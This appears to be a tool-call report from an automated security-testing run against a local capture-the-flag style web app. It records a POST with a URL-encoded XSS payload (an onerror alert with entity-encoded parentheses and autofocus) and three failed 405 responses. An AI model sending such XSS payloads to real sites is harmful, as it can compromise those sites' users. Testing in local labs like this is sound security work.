# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_post_form_flag_extract
- **Call ID**: 3ENw2PKfu97519aTqCBuEzxHGAM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
body: name=%22+onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+autofocus%3D%22
concurrent: 3
content-type: application/x-www-form-urlencoded
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 8192
method: POST
paths: |-
    /page
    /page
    /page
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/3] /page -> Status: 405, Size: 178 bytes
[info] [1/3] /page -> Status: 405, Size: 178 bytes
[info] [3/3] /page -> Status: 405, Size: 178 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1843736550.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:06 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #1 ---
Path: /page
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:06 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>


--- Request #3 ---
Path: /page
Status: 405
Size: 178 bytes
HTTPS: false
Response:
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:06 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page                                              405      178       
[info] 1      /page                                              405      178       
[info] 3      /page                                              405      178       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
